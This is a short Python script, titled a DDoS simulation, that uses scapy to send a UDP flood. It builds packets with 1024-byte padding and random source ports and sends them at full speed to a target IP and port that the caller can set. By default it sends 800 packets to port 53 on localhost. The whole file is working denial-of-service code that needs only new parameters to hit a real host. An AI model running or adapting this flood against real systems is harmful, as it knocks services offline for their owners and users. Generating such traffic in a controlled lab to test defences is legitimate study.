"""
DDoS Simulation: UDP Flood Attack
Sends a large volume of UDP packets to overwhelm the target
"""
from scapy.all import IP, UDP, Raw, send, RandShort
import time

def udp_flood(target_ip="127.0.0.1", target_port=53, packet_count=800, payload_size=1024, rate=0):
    """
    Simulate a UDP flood attack
    
    Args:
        target_ip: Target IP address
        target_port: Target port (default 53 for DNS)
        packet_count: Number of packets to send
        payload_size: Size of payload in bytes
        rate: Inter-packet delay (0 = maximum speed)
    """
    print(f"[*] Starting UDP Flood Attack")
    print(f"[*] Target: {target_ip}:{target_port}")
    print(f"[*] Packets: {packet_count}")
    print(f"[*] Payload Size: {payload_size} bytes")
    print(f"[*] Rate: {'Maximum' if rate == 0 else f'{rate}s delay'}")
    
    start_time = time.time()
    
    # Create UDP packet with random data payload
    payload = Raw(load="X" * payload_size)
    pkt = IP(dst=target_ip)/UDP(sport=RandShort(), dport=target_port)/payload
    
    # Send packets
    send(pkt, count=packet_count, inter=rate, verbose=0)
    
    elapsed = time.time() - start_time
    print(f"[✓] UDP Flood completed in {elapsed:.2f} seconds")
    print(f"[✓] Rate: {packet_count/elapsed:.0f} packets/second")

if __name__ == "__main__":
    udp_flood()
